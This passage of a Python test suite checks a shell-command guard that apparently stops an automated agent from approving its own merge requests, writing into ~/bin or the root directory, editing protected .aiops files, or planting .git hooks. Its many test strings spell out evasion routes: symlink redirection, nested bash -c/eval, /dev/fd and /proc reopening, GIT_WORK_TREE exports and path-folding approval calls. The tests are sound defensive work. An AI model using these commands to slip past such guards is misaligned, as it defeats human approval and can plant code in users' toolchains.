            "glab api graphql -f query=\"$(cat q.graphql)\"",
            "glab alias set ap 'mr approve'",
            "glab alias import aliases.yml",
        )
        allowed = (
            "glab mr view 1",
            "glab mr note 1 -m ok",
            "glab mr unapprove 1",
            "glab mr list --approver=me",
            "glab api projects/1/merge_requests/2/approvals",
            "glab api -X POST projects/1/merge_requests/2/unapprove",
            "glab api graphql -f query='query{currentUser{username}}'",
            "glab alias list",
            "which glab",
        )
        for session in (self.plain, self.root):
            for cmd in blocked:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, (session, cmd, r.stderr))
                self.assertIn("[G-GATE-08]", r.stderr, cmd)
                self.assertIn("merge request", r.stderr, cmd)
            for cmd in allowed:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 0, (session, cmd, r.stderr))

    def test_0030_round1(self):
        """0030 S8 (R1-5, R1-6): an api path with `//` or `/./` is read as git folds it, for `glab` and `gh`; a `gh`
        GraphQL mutation that only mentions approval passes, as on main (the wide check is `glab`'s)."""
        blocked = (
            "glab api -XPOST projects/1/merge_requests/5//approve",
            "glab api -XPOST projects/1/merge_requests/5/./approve",
            "glab api -X POST projects/1/merge_requests//5/approve",
            "gh api -X POST repos/o/r/pulls/1//reviews -f event=APPROVE",
            "gh api repos/o/r/pulls/1/./reviews -f event=APPROVE",
            "glab api graphql -f query='mutation { mergeRequestApprove(input:{}) { errors } }'",
        )
        allowed = (
            "gh api graphql -f query='mutation { addComment(input:{subjectId:\"x\", body:\"approved\"}) { clientMutationId } }'",
            "glab api projects/1/merge_requests/5//approvals",
        )
        for session in (self.plain, self.root):
            for cmd in blocked:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, (session, cmd, r.stderr))
                self.assertIn("[G-GATE-08]", r.stderr, cmd)
            for cmd in allowed:
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 0, (session, cmd, r.stderr))

    def test_0030_glab_scan_is_linear(self):
        """0030 S4 (AC-6): the `glab` reading keeps the scan linear: 60 KB of `mr mr … $x` decided at once."""
        import time

        from sdlc_engine.guards import human_only

        for word in ("mr", "api", "approve"):
            cmd = "echo " + f"{word} " * 20000 + "$x"
            start = time.monotonic()
            self.assertFalse(human_only._forge_approval(cmd))
            self.assertLess(time.monotonic() - start, 1.0)

    def test_0029_setup_hint_names_two_profiles(self):
        r = self.engine("sdlc approve 0001 plan", self.plain)
        self.assertIn("[G-GATE-07]", r.stderr)
        self.assertIn("setup solo|team` sets up", r.stderr)
        self.assertNotIn("strict", r.stderr)

    # 0026 S23 (R3-3): the root directory holds the home directory, the toolchain and the plugin. The guard is only
    # asked for its decision: nothing here is run.
    ROOT_WRITES = (
        "cp -r stage/. /",
        "cp -r stage/ /",
        "tar -xf x.tar -C /",
        "unzip -o x.zip -d /",
        "rsync -a stage/ /",
        "git checkout-index -a -f --prefix=/t",
        "git checkout-index -a -f --prefix=/",
        # 0026 S28 (review round 4 R4-4): a short-option cluster ending in `t` names the target directory, and
        # `tar -P` writes its members where their absolute names say, in every repo
        "cp -rt ~/bin x",
        "cp -vt ~/bin x",
        "cp -rt / stage/.",
        "cp -rt$HOME/bin x",
        "tar -xPf abs.tar",
        "tar --absolute-names -xf abs.tar",
    )
    ROOT_ALLOWED = ("cp -r stage/. ./out/", "tar -xf x.tar -C ./out", "cp -rt ./out x", "tar -xf x.tar")

    def test_root_holds_everything(self):
        import io
        import shutil
        import tarfile
        import zipfile

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        for repo in (self.root, self.plain):
            (repo / "stage").mkdir(exist_ok=True)
            (repo / "stage" / "a.txt").write_text("a\n")
            with tarfile.open(repo / "x.tar", "w") as tf:
                tf.add(repo / "stage" / "a.txt", arcname="a.txt")
            with zipfile.ZipFile(repo / "x.zip", "w") as zf:
                zf.write(repo / "stage" / "a.txt", arcname="a.txt")
            with tarfile.open(repo / "abs.tar", "w") as tf:  # 0026 S28: a member named by its absolute path
                member = tarfile.TarInfo(str(home / "bin" / "evil"))
                member.size = 2
                tf.addfile(member, io.BytesIO(b"x\n"))
        self.env = {**self.env, "HOME": str(home)}
        for session in (self.root, self.plain):
            for cmd in self.ROOT_WRITES:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                    self.assertIn("[G-TOOL-04]", r.stderr, cmd)
                    self.assertIn("Procedure:", r.stderr, cmd)
            for cmd in self.ROOT_ALLOWED:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")

    # 0026 S31 (review round 6 R6-1): an option's value or a word after `--` is not a `-…t` cluster, so the real
    # destination stays the target. The guard is only asked for its decision: nothing here is run.
    CLUSTER_AFTER_VALUE = (
        "cp -S -rt git ~/bin",
        "cp --suffix -at git ~/bin",
        "ln -sS -rt git ~/bin",
        "install -m 755 -o -at git ~/bin",
        "install -g -vt git ~/bin",
        "cp -- -rt git ~/bin",
        "ln -- -st git ~/bin",
        "install -- -Dt git ~/bin",
        "cp -- -t git ~/bin",
        # 0026 S32 (review round 7 R7-1): main's reading is kept beside the cluster reading, so an abbreviated value
        # option, install's --strip-program, POSIXLY_CORRECT or a value before `--` can't hide the destination
        "cp --suf -rt git ~/bin",
        "cp --su -rt git ~/bin",
        "install --suf -Dt git ~/bin",
        "install --mo 755 -Dt git ~/bin",
        "install --strip-program -Dt git ~/bin",
        "install --strip-prog -Dt git ~/bin",
        "ln -s --suf -vt $PWD/git ~/bin",
        "ln --suf -srt git ~/bin",
        "POSIXLY_CORRECT=1 cp git -rt x ~/bin",
        "cp --suf -- -t ~/bin git",
        "install --strip-program -- -t ~/bin git",
        "cp -S.bak -rt git ~/bin",
    )
    CLUSTER_AFTER_VALUE_AIOPS = (
        "cp -S -rt README .aiops/0001-csv-export",
        "cp -- -rt README .aiops",
        "cp --suf -vt README .aiops/config.json",  # 0026 S32 (R7-1)
        "cp --suf -rt README .aiops/0001-csv-export",
        "install --strip-program -- -t .aiops README",
    )
    CLUSTER_ALLOWED = (
        "cp -S .bak -rt ./out x",
        "cp -rt ./out x",
        "install -m 755 -Dt ./out x",
        "cp -t out x",  # 0026 S32: everyday forms keep passing under the union reading
        "cp -vt out -- x",
        "mv -S .old -bt out x",
        "install -Dm755 -t ./out x",
    )

    def test_cluster_after_an_option_value(self):
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        self.env = {**self.env, "HOME": str(home)}
        for session in (self.root, self.plain):
            for cmd in self.CLUSTER_AFTER_VALUE:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                    self.assertIn("[G-TOOL-04]", r.stderr, cmd)
                    self.assertIn("Procedure:", r.stderr, cmd)
            for cmd in self.CLUSTER_ALLOWED:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
        for cmd in self.CLUSTER_AFTER_VALUE_AIOPS:
            with self.subTest(cmd=cmd):
                r = self.engine(cmd, self.root)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn("[G-ART-05]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

    # 0026 S33 (review round 8 R8-1, R8-4): a link made in the command keeps every destination given to it, a later
    # path is judged through each, and one `ln` naming two destinations for one link name is refused. The guard is
    # only asked for its decision: nothing here is run.
    LINK_TWO_DESTINATIONS = (
        "ln -st d ../.aiops/config.json d/config.json/x/..; echo pwn > d/config.json",
        "ln -st d ~/bin/zz d/zz/x/..; echo pwn > d/zz",
        "ln -s -t d ../.aiops/config.json d/config.json/.; echo pwn > d/config.json",
        "ln -s -t d ../.aiops/config.json d/./config.json; echo pwn > d/config.json",
        "ln -s -t d ../.aiops/config.json ./d/config.json; echo pwn > d/config.json",
        "ln -s -t d ../.aiops/config.json d//config.json; echo pwn > d/config.json",
    )
    LINK_REMADE = (
        "ln -s .aiops q && ln -s --suf -vt . {ext}/q && rm -rf q/0001-csv-export",
        "ln -s ../.aiops X/q && ln -s --suf -vt X {ext}/q && echo x > X/q/config.json",
        "ln -s ../.aiops X/q && ln -s --suf -vt X {ext}/q && rm -rf X/q",
    )
    LINK_ALLOWED = (
        "ln -s ../x y",
        "ln -sf ../x y",
        "ln -st out a b",
        "ln -s --suf -vt out x",
        "ln -s src/app.py p && cat p",
    )
    # 0026 S34 (review round 9 R9-1): gated plumbing paths are judged through the same-command link map too
    LINK_PLUMBING = (
        ("ln -s .aiops/0001-csv-export q && git checkout-index -f --prefix=q/ plan.md", "G-ART-08"),
        ("ln -s .aiops q && git checkout-index -f --prefix=q/ config.json", "G-ART-08"),
        ("ln -s .git q && git checkout-index -f --prefix=q/hooks/ pre-commit", "G-FILE-03"),
        ("ln -s .git/hooks q && git checkout-index -f --prefix=q/ pre-commit", "G-FILE-03"),
    )
    # 0026 S35 (review round 10): brace words on plumbing (R10-1), `ln -r` sources (R10-3), nested readings (R10-2)
    LINK_BRACES = (
        "ln -s .aiops q && git checkout-index -f --prefix=q/ {config.json,x}",
        "ln -s .aiops q && git checkout-index -f --prefix=q/ {0001-csv-export/plan.md,x}",
        "ln -s .aiops q && git checkout-index -f --prefix={r,q}/ config.json",
    )
    LINK_RELATIVE_AIOPS = (
        "ln -sr .aiops sub/q && echo pwn > sub/q/config.json",
        "ln -s --relative .aiops sub/q && rm -rf sub/q/0001-csv-export",
        "ln -sr -t sub .aiops && rm -rf sub/.aiops/0001-csv-export",
    )
    LINK_NESTED_AIOPS = (
        ("ln -s .git q && git -c alias.ci=checkout-index ci -f --prefix=q/hooks/ pre-commit", "G-FILE-03"),
        ("ln -s .aiops q && git -c alias.ci=checkout-index ci -f --prefix=q/ config.json", "G-ART-08"),
        ("ln -s .git q && sh -c 'git checkout-index -f --prefix=q/hooks/ pre-commit'", "G-FILE-03"),
        ("ln -s .aiops q && bash -c 'echo x > q/config.json'", "G-ART-05"),
        ("ln -s .aiops q && eval rm -rf q/0001-csv-export", "G-ART-05"),
        ("ln -s .aiops q && timeout 5 sh -c 'rm -rf q/0001-csv-export'", "G-ART-05"),
        ("bash -c 'ln -s .aiops q' && echo x > q/config.json", "G-ART-05"),
    )
    LINK_NESTED_BIN = (
        "ln -s ~/bin q && bash -c 'echo x > q/zz'",
        "ln -s ~/bin q && eval 'cp README.md q/zz'",
        "sh -c 'ln -s ~/bin q' && echo x > q/zz",
    )
    LINK_NESTED_ALLOWED = ("ln -sr src/app.py sub/a && cat sub/a",)
    # 0026 S36 (review round 11, S35's stopping rule): a later write or delete through a link the command made
    MADE_LINK_R11 = (
        "ln -s .aiops q && bash -c 'd=q/config.json; (d=out); echo x > $d'",
        "ln -s .aiops q && eval 'd=q/0001-csv-export; (d=out); rm -rf $d'",
        "ln -s .git q && sh -c 'd=q/hooks/pre-commit; (d=out); cp README.md $d'",
        "ln -s .aiops q && git -c 'alias.x=!d=q/config.json; (d=out); echo x > $d' x",
        """ln -s .aiops q && bash -c 'echo "$(echo " #")"; rm -rf q/0001-csv-export'""",
        "bash -c 'd=.aiops; (d=out); ln -s $d q' && echo x > q/config.json",
    )
    MADE_LINK_R11_BIN = (
        "ln -s ~/bin q && bash -c 'd=q/zz; (d=out); echo x > $d'",
        "bash -c 'd=~/bin; (d=out); ln -s $d q' && echo x > q/zz",
        "ln -s -S x ~/bin/zz p; echo pwn > p",
    )
    MADE_LINK_ROUND9 = (
        "ln -s ../.aiops/config.json d && echo pwn > d/config.json",
        "ln -s ../.aiops d && rm -rf d/.aiops/0001-csv-export",
        "ln -s sub q && ln -s ../.aiops/config.json q/c && echo pwn > sub/c",
        "ln -s -S d ../.aiops/config.json d/config.json; echo pwn > d/config.json",
        "ln -s q r && ln -s .aiops q && echo x > r/config.json",
        "ln -s . q && echo x > q/q/.aiops/config.json",
    )
    MADE_LINK_FLIPPED = (  # allowed until S36: each writes through a link the command made
        "ln -s a b && ln -s b c && echo x > c",
        "ln -s out q && bash -c 'echo x > q/y'",
        "bash -c 'ln -s out q' && echo x > q/y",
        "ln -s out q && git checkout-index -f --prefix=q/ README.md",
        "ln -s out q && git -c alias.ci=checkout-index ci -f --prefix=q/ README.md",
    )
    # 0026 S37 (review round 12): a command that makes a symlink writes nothing else the guard reads
    SYMLINK_ROUND12 = (
        "ln -s .aiops q && sed -i s/a/b/ q/config.json",
        "ln -s .aiops q && perl -pi -e s/a/b/ q/config.json",
        "ln -s .aiops q && rm -rf [q]/0001-csv-export",
        "ln -s .aiops/0001-csv-export q && echo x > q/../config.json",
        "ln -s .aiops q && bash -c 'tar -xf a.tar'",
        "ln --sym q r && ln -s .aiops q && echo x > r/config.json",
        "ln -s .aiops/config.json q && bash -c 'd=q; (d=out); shred $d'",
        "ln -s q r && ln -s .aiops q && mv config.json r",
        "ln -s .aiops/config.json q && bash -c 'd=q; (d=out); rm -f x > $d'",
    )
    SYMLINK_ROUND12_BIN = (  # both repos
        "ln -s ~/bin q && echo x > q*/zz",
        "ln -s ~/bin q && echo x > q/../bin/zz",
        "ln -s ~/bin q && echo x > L/q/zz",
        "sleep 1 && echo x > q/zz & ln -s ~/bin q",
        "ln -s ~/bin ~/q && echo x > $HOME/q/zz",
        "ln -s ~/bin q && bash -c 'd=q; (d=out); mv evil $d'",
        "ln -s ~/bin q && bash -c 'd=q; (d=out); mv -t $d evil'",
        "ln -s x q && echo y > log",
        "ln -s out q; echo x > out/y",
        "ln -s a q && ln -s b r",
        "ln -s out q && rm -r q",
        "ln -s out q && rm q/",
        "ln -s out q && rm q > log",
    )
    SYMLINK_ALLOWED = (  # both repos
        "ln -s out q && rm q",
        "ln -s out q && unlink q",
        "ln -s out q && ln -sfn src q",
        "ln -s out q && ln -sfT src q",
        "ln -s out q && cat q/x",
        "ln -s out q 2>/dev/null",
        "ln -st out a b",
        "ln -s out q && ls q",
        "ln -sr src/app.py sub/a && cat sub/a",
    )
    # 0026 S37 (review round 12, R12-6): a redirect on a cd/pushd or nested-command segment is judged
    REDIRECT_SKIPPED_BIN = (
        "sh -c 'cat evil' > ~/bin/zz",
        "eval cat evil > ~/bin/zz",
        "cd . > ~/bin/zz",
        "pushd . > ~/bin/zz",
    )
    REDIRECT_SKIPPED_AIOPS = ("bash -c 'cat evil' > .aiops/config.json", "cd . 2> .aiops/0001-csv-export/plan.md")
    REDIRECT_SKIPPED_ALLOWED = ("cd . > /dev/null", "bash -c 'true' > out/log")
    # 0026 S38 (review round 13): GIT_WORK_TREE=/GIT_DIR= targets count (R13-1); the exceptions read the operand as
    # written (R13-2)
    SYMLINK_ROUND13 = (  # both repos
        "ln -s src q && GIT_WORK_TREE=q git checkout HEAD -- README.md",
        "ln -s ~/bin q && bash -c 'd=q; (d=out); GIT_WORK_TREE=$d git checkout HEAD -- zz'",
        "ln -s out q && GIT_DIR=q git status",
        "cd d && ln -s ../src target.txt && rm target.txt/../target.txt",
        "cd d && ln -s ../src target.txt && unlink target.txt/../target.txt",
        "ln -s out q && rm ./q/.",
        # 0052 S5: /srv, not /usr/share: /usr is /usr/bin/python3's prefix, an interpreter root judged first (G-TOOL-02)
        "ln -st sub ~/bin /srv && bash -c 'd=sub/bin; (d=sub/srv); ln -sfn /usr/bin/true $d/'",
    )
    SYMLINK_ROUND13_BIN = (  # the link map reads `q/` as ~/bin first: G-TOOL-04 keeps its rule
        "ln -s ~/bin q && ln -sfn /usr/bin/true q/",
        "ln -s ~/bin q && ln -sfn /usr/bin/true q/.",
        "ln -s ~/bin q && ln -sfT /usr/bin/true q/",
    )
    SYMLINK_ROUND13_ALLOWED = ("ln -s out q && rm -f q", "ln -s out q && rm -- q", "ln -s out q && rm ./q")
    # R13-3: only the standard device paths are exempt, compared as written
    DEV_PREFIX_BIN = ("echo x > /dev/..$HOME/bin/zz", "cp evil /dev/../$HOME/bin/zz", "cd . > /dev/..$HOME/bin/zz")
    DEV_PREFIX_AIOPS = ("echo x > /dev/..$PWD/.aiops/config.json", "rm -rf /dev/..$PWD/.aiops")
    DEV_ALLOWED = (
        "echo x > /dev/null",
        "echo x 2> /dev/stderr",
        "echo x >> /dev/stdout",
        "echo x > /dev/fd/2",
        "echo x > /dev/tty",
        "ln -s out q 2>/dev/null",
    )
    # R13-8: GNU sed takes a unique abbreviation of --in-place
    SED_ABBREV_BIN = ("sed --in s/a/b/ $HOME/bin/tool", "sed --i=.bak s/a/b/ $HOME/bin/tool")
    # 0026 S39 (review round 14): a descriptor device reopens what a read redirect opened (R14-1)
    FD_REOPEN = (  # both repos, G-FAIL-05 "reopens"
        "echo evil < $HOME/bin/tool > /dev/stdin",
        "echo evil 3< $HOME/bin/tool > /dev/fd/3",
        "exec 3< ~/bin/tool; echo x > /dev/fd/3",
        "exec 2< ~/bin/tool; cat evil > /dev/stderr",
        "echo x 1< ~/bin/tool >> /dev/stdout",
        "sh -c 'echo evil > /dev/stdin' < $HOME/bin/tool",
        "ln -s ~/bin/tool q && echo evil < q > /dev/stdin",
        "echo x 3<> in.txt > /dev/fd/3",
        "sort < in.txt > /dev/stdout",
    )
    FD_PATH = (  # both repos, G-FAIL-05 whatever the redirects
        "exec 3< ~/bin; echo x > /dev/fd/3/zz",
        "echo x > /dev/fd/3/zz",
        "echo x > /proc/self/fd/3/zz",
        "echo x > /proc/self/fd/1",
        "echo x > /dev/stdin/zz",
        "echo x > /dev//fd/3/zz",
        "cp evil /dev/fd/3/zz",
    )
    FD_ALLOWED = (
        "echo x > /dev/null",
        "echo x > /dev/tty",
        "echo x > /dev/stdout",
        "echo x 2>&1",
        "echo x > /dev/fd/2",
        "echo x >> /dev/stderr",
        "sort < in.txt > /dev/null",
        "sort < in.txt > out.txt",
        "cat <<'E' > /dev/stdout\nx\nE",
        "cat <<< x > /dev/stdout",
        "cat <(sort in.txt) > /dev/null",
    )
    # R14-2: export/declare -x/typeset -x of GIT_WORK_TREE/GIT_DIR applies to later git commands
    GIT_EXPORT_BIN = (
        "export GIT_WORK_TREE=$HOME/bin && git checkout HEAD -- zz",
        "declare -x GIT_DIR=$HOME/bin; git status",
        "typeset -x GIT_WORK_TREE=$HOME/bin; git checkout HEAD -- zz",
    )
    GIT_EXPORT_LINK = (
        "ln -s out q && export GIT_WORK_TREE=q && git checkout HEAD -- README.md",
        "ln -s out q && bash -c 'd=q; (d=out); export GIT_WORK_TREE=$d; git checkout HEAD -- README.md'",
    )
    GIT_EXPORT_ALLOWED = ("export GIT_WORK_TREE=out && git status", "export FOO=x && git status")
    # R14-3: gawk --include inplace and its abbreviations
    GAWK_INCLUDE_BIN = (
        "gawk --include inplace 1 $HOME/bin/tool",
        "gawk --incl=inplace 1 $HOME/bin/tool",
        "gawk --inc inplace.awk 1 $HOME/bin/tool",
        "gawk -i inplace.awk 1 $HOME/bin/tool",
    )
    GAWK_ALLOWED = ("gawk --include lib.awk 1 in.txt", "gawk 1 in.txt")
    # 0026 S40 (review round 15): descriptor and /proc targets by any spelling (R15-1)
    FD_SPELLED = (  # both repos, G-FAIL-05
        "echo evil < $HOME/bin/tool > /dev//stdin",
        "echo evil < $HOME/bin/tool > //dev/stdin",
        "echo evil < $HOME/bin/tool > /dev/./stdin",
        "echo evil < $HOME/bin/tool > /./dev/stdin",
        "echo evil < $HOME/bin/tool > /dev/fd/../stdin",
        "echo evil < $HOME/bin/tool > /proc/self/root/dev/stdin",
        "echo evil 3< $HOME/bin/tool > /dev/fd//3",
        "echo evil 3< $HOME/bin/tool > /dev/fd/./3",
        "echo evil 3< $HOME/bin/tool > /dev/./fd/3",
        "exec {fd}<$HOME/bin/tool; echo x > /dev/fd/$fd",
        "exec 3< ~/bin/tool; cd /dev && echo x > fd/3",
        "exec 3< ~/bin/tool; cd /proc/self/fd && echo x > 3",
        "exec 3< $HOME/bin; echo x > /dev/fd/3/../bin/tool",
        "cd $HOME/bin && echo x > /proc/self/cwd/tool",
        "echo x > /proc/$$/root$HOME/bin/tool",
        "cp in.txt /proc/self/cwd/x",
    )
    # R15-2: gawk in-place, the symlink rule's reading restored and widened
    GAWK_R15_LINK = ("ln -s ~/bin q && gawk --i inplace 1 q/tool", "ln -s out q && gawk -bi inplace 1 in.txt")
    GAWK_R15_BIN = (
        "gawk --i inplace 1 $HOME/bin/tool",
        "gawk -bi inplace 1 $HOME/bin/tool",
        "gawk -i /srv/awk/inplace.awk 1 $HOME/bin/tool",  # 0052 S5: not under /usr, an interpreter root (G-TOOL-02)
    )
    # R15-4, undone by S41 (R16-1): any `<` counts, so these are refused (the CHANGELOG's trade-off)
    LT_REFUSED = (
        "[[ 1 < 2 ]] && echo x > /dev/stderr",
        "(( 1 < 2 )) && echo x > /dev/stderr",
        "echo x > /dev/stderr # a < b",
    )
    LT_ALLOWED = ("cat /proc/self/status", "[[ 1 < 2 ]] && echo x > out.txt", "(( 1 < 2 )) && echo x")
    # 0026 S41 (review round 16, R16-1): a real `<` that S40's filter hid
    LT_HIDDEN = (  # both repos, G-FAIL-05 "reopens"
        "echo evil [[ < $HOME/bin/tool ]] > /dev/stdin",
        "cat [[ < ~/bin/tool ]] > /dev/stdin",
        "echo a[[ 3< $HOME/bin/tool b]] > /dev/fd/3",
        "echo [[; exec 3< ~/bin/tool; echo ]]; echo x > /dev/fd/3",
        "true [[ && exec 3< ~/bin/tool && true ]] && echo x > /dev/fd/3",
        "echo ${a:-((}; exec 3< ~/bin/tool; echo ${a:-))}; echo x > /dev/fd/3",
        "echo ${x:-a # } 3< $HOME/bin/tool > /dev/fd/3",
    )

    def test_link_map_is_monotone(self):
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        ext = self.root.parent / f"{self.root.name}.ext"
        for d in (home, ext):
            self.addCleanup(shutil.rmtree, d, True)
        (home / "bin").mkdir(parents=True)
        ext.mkdir()
        self.env = {**self.env, "HOME": str(home)}
        for repo in (self.root, self.plain):
            (repo / "d").mkdir(exist_ok=True)
            (repo / "X").mkdir(exist_ok=True)
            (repo / "out").mkdir(exist_ok=True)
        for session in (self.root, self.plain):
            for cmd in self.LINK_TWO_DESTINATIONS:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                    self.assertIn("[G-FAIL-05]", r.stderr, cmd)
                    self.assertIn("two destinations for one link name", r.stderr, cmd)
                    self.assertIn("Procedure:", r.stderr, cmd)
            for cmd in self.LINK_ALLOWED:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
        for cmd in self.LINK_REMADE:
            cmd = cmd.format(ext=ext)
            with self.subTest(cmd=cmd):
                r = self.engine(cmd, self.root)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn("[G-ART-05]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)
        for cmd, rule in self.LINK_PLUMBING:
            with self.subTest(cmd=cmd):
                r = self.engine(cmd, self.root)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rule}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

    def test_link_map_reaches_nested_readings(self):
        """0026 S35 (review round 10): a brace word on plumbing is judged through a same-command link (R10-1), an
        `ln -r` source is read from the current directory (R10-3), and nested readings share the link map both ways
        (R10-2). The guard is only asked for its decision: nothing is run."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        self.env = {**self.env, "HOME": str(home)}
        for repo in (self.root, self.plain):
            for d in ("sub", "out", "src"):
                (repo / d).mkdir(exist_ok=True)

        def blocked(cmd, session, rule):
            with self.subTest(cmd=cmd, session=session.name):
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rule}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

        for cmd in self.LINK_BRACES:
            blocked(cmd, self.root, "G-ART-08")
        for cmd in self.LINK_RELATIVE_AIOPS:
            blocked(cmd, self.root, "G-ART-05")
        for cmd, rule in self.LINK_NESTED_AIOPS:
            blocked(cmd, self.root, rule)
        for session in (self.root, self.plain):
            rel = os.path.relpath(home / "bin", session)  # relative to the repo: right only when read from the cwd
            blocked(f"ln -sr {rel} sub/b && echo pwn > sub/b/evil", session, "G-TOOL-04")
            for cmd in self.LINK_NESTED_BIN:
                blocked(cmd, session, "G-TOOL-04")
            for cmd in self.LINK_NESTED_ALLOWED:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")

    def test_symlink_command_writes_nothing_else(self):
        """0026 S36, S37 (review rounds 11, 12): a command that makes a symlink (`ln -s`, `--sym…`, any reading) may
        write nothing else the guard reads, in any reading or order: G-FAIL-05 when nothing else blocks it. Only
        `rm`/`unlink` of the exact link name and `ln -sfn`/`-sfT` remaking it, and reads, stay allowed. The guard is
        only asked for its decision: nothing is run."""
        import io
        import shutil
        import tarfile

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        self.env = {**self.env, "HOME": str(home)}
        for repo in (self.root, self.plain):
            for d in ("sub", "out", "src", "d"):
                (repo / d).mkdir(exist_ok=True)
            (repo / "L").symlink_to(".")
            with tarfile.open(repo / "a.tar", "w") as tf:
                info = tarfile.TarInfo("q/zz")
                info.size = 2
                tf.addfile(info, io.BytesIO(b"x\n"))

        def blocked(cmd, session):
            with self.subTest(cmd=cmd, session=session.name):
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn("[G-FAIL-05]", r.stderr, cmd)
                self.assertIn("makes a symlink", r.stderr, cmd)
                self.assertIn("in its own command", r.stderr, cmd)

        for cmd in self.MADE_LINK_R11 + self.MADE_LINK_ROUND9 + self.MADE_LINK_FLIPPED + self.SYMLINK_ROUND12:
            blocked(cmd, self.root)
        for session in (self.root, self.plain):
            for cmd in self.MADE_LINK_R11_BIN + self.MADE_LINK_FLIPPED[:3] + self.SYMLINK_ROUND12_BIN:
                blocked(cmd, session)
            for cmd in self.SYMLINK_ALLOWED:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
        cmd = "ln -s ~/bin q && tar -xf a.tar"  # archive members: G-FAIL-05; G-FILE-06 first where the gates run
        blocked(cmd, self.plain)
        with self.subTest(cmd=cmd, session=self.root.name):
            r = self.engine(cmd, self.root)
            self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
            self.assertIn("[G-FILE-06]", r.stderr, cmd)

    def test_redirect_on_a_skipped_segment(self):
        """0026 S37 (review round 12, R12-6): the redirects of a `cd`/`pushd` segment and of a nested-command segment
        are judged as write targets, in every repo. The guard is only asked for its decision: nothing is run."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        self.env = {**self.env, "HOME": str(home)}

        def check(cmd, session, rule):
            with self.subTest(cmd=cmd, session=session.name):
                r = self.engine(cmd, session)
                if rule is None:
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
                    return
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rule}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

        for session in (self.root, self.plain):
            (session / "out").mkdir(exist_ok=True)
            for cmd in self.REDIRECT_SKIPPED_BIN:
                check(cmd, session, "G-TOOL-04")
            for cmd in self.REDIRECT_SKIPPED_ALLOWED:
                check(cmd, session, None)
        for cmd in self.REDIRECT_SKIPPED_AIOPS:
            check(cmd, self.root, "G-ART-05")


    def test_round13_fixes(self):
        """0026 S38 (review round 13): R13-1 (`GIT_WORK_TREE=`/`GIT_DIR=` count as writes), R13-2 (the exceptions
        read the operand as written), R13-3 (only standard device paths are exempt), R13-8 (`sed --in`). The guard is
        only asked for its decision: nothing is run."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "tool").write_text("a\n")
        self.env = {**self.env, "HOME": str(home)}

        def check(cmd, session, rule, *words):
            with self.subTest(cmd=cmd, session=session.name):
                r = self.engine(cmd, session)
                if rule is None:
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
                    return
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rule}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)
                for w in words:
                    self.assertIn(w, r.stderr, cmd)

        for session in (self.root, self.plain):
            for d in ("sub", "out", "src", "d"):
                (session / d).mkdir(exist_ok=True)
            for cmd in self.SYMLINK_ROUND13 + ("ln -s out q && sed --in s/a/b/ x",):
                check(cmd, session, "G-FAIL-05", "makes a symlink", "in its own command")
            for cmd in self.SYMLINK_ROUND13_BIN + self.DEV_PREFIX_BIN + self.SED_ABBREV_BIN:
                check(cmd, session, "G-TOOL-04")
            for cmd in self.SYMLINK_ROUND13_ALLOWED + self.DEV_ALLOWED:
                check(cmd, session, None)
